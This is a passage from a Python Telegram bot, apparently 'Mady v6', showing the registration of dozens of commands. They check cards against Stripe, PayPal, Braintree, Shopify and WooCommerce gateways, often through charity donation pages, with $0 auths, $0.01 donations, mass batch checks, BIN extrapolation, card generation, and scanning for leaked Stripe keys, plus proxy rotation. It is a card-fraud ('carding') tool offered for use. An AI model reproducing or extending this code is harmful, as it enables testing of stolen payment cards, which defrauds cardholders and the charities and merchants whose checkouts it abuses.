    application.add_handler(CommandHandler("c4", charge4_command))  # /c4 → /charge4
    application.add_handler(CommandHandler("c5", charge5_command))  # /c5 → /charge5
    application.add_handler(CommandHandler("ws", woostripe_command))  # /ws → /woostripe
    application.add_handler(CommandHandler("wsa", woostripe_auth_command))  # /wsa → /woostripe_auth
    application.add_handler(CommandHandler("wsc", woostripe_charge_command))  # /wsc → /woostripe_charge
    application.add_handler(CommandHandler("ms", madystripe_command))  # /ms → /madystripe
    application.add_handler(CommandHandler("pp", paypal_command))  # /pp → /paypal
    application.add_handler(CommandHandler("ppc", paypal_charge_command))  # /ppc → /paypal_charge
    application.add_handler(CommandHandler("pp01", paypal_donate_command))  # /pp01 → /paypal_donate $0.01
    application.add_handler(CommandHandler("paypal_donate", paypal_donate_command))
    application.add_handler(CommandHandler("mpp01", mass_paypal_donate_command))  # /mpp01 → /mass_paypal_donate
    application.add_handler(CommandHandler("sc2", stripe_charity_command))  # /sc2 → /stripe_charity
    application.add_handler(CommandHandler("stripe_charity", stripe_charity_command))
    application.add_handler(CommandHandler("msc2", mass_stripe_charity_command))  # /msc2 → /mass_stripe_charity
    application.add_handler(CommandHandler("mass_stripe_charity", mass_stripe_charity_command))
    application.add_handler(CommandHandler("co", checkout_command))  # /co → /checkout
    application.add_handler(CommandHandler("bt", braintree_command))  # /bt → /braintree
    application.add_handler(CommandHandler("sc", stripecharge_command))  # /sc → /stripecharge
    application.add_handler(CommandHandler("ba", braintreeauth_command))  # /ba → /braintreeauth
    application.add_handler(CommandHandler("b3", braintree_laguna_command))  # /b3 → /braintree_laguna
    application.add_handler(CommandHandler("braintree_laguna", braintree_laguna_command))
    application.add_handler(CommandHandler("mb3", mass_braintree_laguna_command))  # /mb3 → /mass_braintree_laguna
    application.add_handler(CommandHandler("lions", lions_club_command))  # /lions → Lions Club $5
    application.add_handler(CommandHandler("lc5", lions_club_command))  # /lc5 → Lions Club $5
    application.add_handler(CommandHandler("mlions", mass_lions_club_command))  # /mlions → mass Lions Club
    
    # Stripe Verified AUTH Gates (dynamic PK extraction)
    application.add_handler(CommandHandler("sa1", foe_auth_command))  # /sa1 → Auth $0
    application.add_handler(CommandHandler("msa1", mass_foe_auth_command))  # /msa1 → mass Auth $0
    application.add_handler(CommandHandler("sa2", charitywater_auth_command))  # /sa2 → Auth $0
    application.add_handler(CommandHandler("msa2", mass_charitywater_auth_command))  # /msa2 → mass Auth $0
    application.add_handler(CommandHandler("sa3", donorschoose_auth_command))  # /sa3 → Auth $0
    application.add_handler(CommandHandler("msa3", mass_donorschoose_auth_command))  # /msa3 → mass Auth $0
    application.add_handler(CommandHandler("sa4", newschools_auth_command))  # /sa4 → Auth $0
    application.add_handler(CommandHandler("msa4", mass_newschools_auth_command))  # /msa4 → mass Auth $0
    application.add_handler(CommandHandler("sa5", ywca_auth_command))  # /sa5 → Auth $0
    application.add_handler(CommandHandler("msa5", mass_ywca_auth_command))  # /msa5 → mass Auth $0
    
    # VBV/3DS Lookup
    application.add_handler(CommandHandler("vbv", vbv_lookup_command))  # /vbv → VBV/3DS lookup
    application.add_handler(CommandHandler("sk", sk_validate_command))  # /sk → SK validator
    application.add_handler(CommandHandler("skc", sk_charge_command))  # /skc → SK charge $1
    application.add_handler(CommandHandler("mskc", mass_sk_charge_command))  # /mskc → mass SK charge $1
    application.add_handler(CommandHandler("pk", pk_finder_command))  # /pk → PK/SK finder
    application.add_handler(CommandHandler("extrap", extrap_command))  # /extrap → BIN Extrapolator
    application.add_handler(CommandHandler("gencheck", gencheck_command))  # /gencheck → Generate + Check
    application.add_handler(CommandHandler("masspk", masspk_command))  # /masspk → Mass PK/SK Scanner (file support)
    application.add_handler(CommandHandler("sk2pk", sk_to_pk_command))  # /sk2pk → SK to PK extractor
    application.add_handler(CommandHandler("ccn", ccn_command))  # /ccn → Stripe CCN $20
    application.add_handler(CommandHandler("pa", pariyatti_auth_command))  # /pa → Pariyatti Auth $0
    application.add_handler(CommandHandler("mpa", mass_pariyatti_auth_command))  # /mpa → Mass Pariyatti Auth $0
    
    application.add_handler(CommandHandler("ade", adespresso_auth_command))  # /ade → AdEspresso Auth $0
    application.add_handler(CommandHandler("bac", bellalliance_charge_command))  # /bac → Bell Alliance $5 CAD
    application.add_handler(CommandHandler("par", pariyatti_auth_command))  # /par → Pariyatti Auth $0
    application.add_handler(CommandHandler("coa", checkoutauth_command))  # /coa → /checkoutauth
    application.add_handler(CommandHandler("bl", blemart_command))  # /bl → /blemart
    application.add_handler(CommandHandler("dp", districtpeople_command))  # /dp → /districtpeople
    application.add_handler(CommandHandler("bg", bgddesigns_command))  # /bg → /bgddesigns
    application.add_handler(CommandHandler("sv", saintvinson_givewp_command))  # /sv → /saintvinson
    application.add_handler(CommandHandler("sf", staleks_florida_command))  # /sf → /staleks
    application.add_handler(CommandHandler("cf", ccfoundation_command))  # /cf → /ccfoundation
    application.add_handler(CommandHandler("sn", shopify_nano_command))  # /sn → /shopify_nano
    application.add_handler(CommandHandler("shc", shopify_charge_command))  # /shc → Shopify Charge
    application.add_handler(CommandHandler("mshc", mass_shopify_charge_command))  # /mshc → Shopify Charge batch
    application.add_handler(CommandHandler("wsb", wsc_auth_command))  # /wsb → /wsc_auth (browser)
    
    # SHORT ALIAS COMMANDS (Mass checks)
    application.add_handler(CommandHandler("m", mass_check_command))  # /m → /mass
    application.add_handler(CommandHandler("mc1", mass_charge1_command))  # /mc1 → /mass_charge1
    application.add_handler(CommandHandler("mc2", mass_charge2_command))  # /mc2 → /mass_charge2
    application.add_handler(CommandHandler("mc3", mass_charge3_command))  # /mc3 → /mass_charge3
    application.add_handler(CommandHandler("mc4", mass_charge4_command))  # /mc4 → /mass_charge4
    application.add_handler(CommandHandler("mc5", mass_charge5_command))  # /mc5 → /mass_charge5
    application.add_handler(CommandHandler("msa", mass_stripe_auth_command))  # /msa → /mass_stripe_auth
    application.add_handler(CommandHandler("ms20", mass_stripe_20_command))  # /ms20 → /mass_stripe_20
    application.add_handler(CommandHandler("mse", mass_stripe_epicalarc_command))  # /mse → /mass_stripe_epicalarc
    application.add_handler(CommandHandler("mws", mass_woostripe_command))  # /mws → /mass_woostripe
    application.add_handler(CommandHandler("mwsa", mass_woostripe_auth_command))  # /mwsa → /mass_woostripe_auth
    application.add_handler(CommandHandler("mwsc", mass_woostripe_charge_command))  # /mwsc → /mass_woostripe_charge
    application.add_handler(CommandHandler("mms", mass_madystripe_command))  # /mms → /mass_madystripe
    application.add_handler(CommandHandler("mpp", mass_paypal_command))  # /mpp → /mass_paypal
    application.add_handler(CommandHandler("mppc", mass_paypal_charge_command))  # /mppc → /mass_paypal_charge
    application.add_handler(CommandHandler("mco", mass_checkout_command))  # /mco → /mass_checkout
    application.add_handler(CommandHandler("mbt", mass_braintree_command))  # /mbt → /mass_braintree
    application.add_handler(CommandHandler("mbl", mass_blemart_command))  # /mbl → /mass_blemart
    application.add_handler(CommandHandler("mdp", mass_districtpeople_command))  # /mdp → /mass_districtpeople
    application.add_handler(CommandHandler("mbg", mass_bgddesigns_command))  # /mbg → /mass_bgddesigns
    application.add_handler(CommandHandler("msv", mass_saintvinson_givewp_command))  # /msv → /mass_saintvinson
    application.add_handler(CommandHandler("msf", mass_staleks_florida_command))  # /msf → /mass_staleks
    application.add_handler(CommandHandler("mcf", mass_ccfoundation_command))  # /mcf → /mass_ccfoundation
    application.add_handler(CommandHandler("msn", mass_shopify_nano_command))  # /msn → /mass_shopify_nano
    
    application.add_handler(CommandHandler("stop", stop_check_command))
    application.add_handler(CommandHandler("stop1", stop_check_command))
    application.add_handler(CommandHandler("stop2", stop_check_command))
    application.add_handler(CommandHandler("stop3", stop_check_command))
    application.add_handler(CommandHandler("stop4", stop_check_command))
    application.add_handler(CommandHandler("stop5", stop_check_command))
    
    # Paired Check Commands (single file on two gateways simultaneously)
    application.add_handler(CommandHandler("paired_ps", paired_paypal_stripe_command))
    application.add_handler(CommandHandler("paired_bp", paired_braintree_paypal_command))
    application.add_handler(CommandHandler("paired_ss", paired_shopify_stripe_command))
    application.add_handler(CommandHandler("paired_bs", paired_braintree_stripe_command))
    
    # Document handler MUST come before text handler
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    
    # Text handler (with inverted COMMAND filter to avoid commands)
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    # Register error handler
    application.add_error_handler(error_handler)
    
    print(f"{F}[*] Bot is running! Press Ctrl+C to stop.{RESET}")
    print(f"{F}[*] Error logging enabled: logs/bot_errors.log{RESET}")
    print(f"{F}[*] Runtime logging enabled: logs/bot_runtime_*.log{RESET}")
    print(f"{ORANGE}[*] Mady v6 features active: Cache, Retry, Proxy Rotation, Analytics{RESET}")
    
    # Run the bot
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()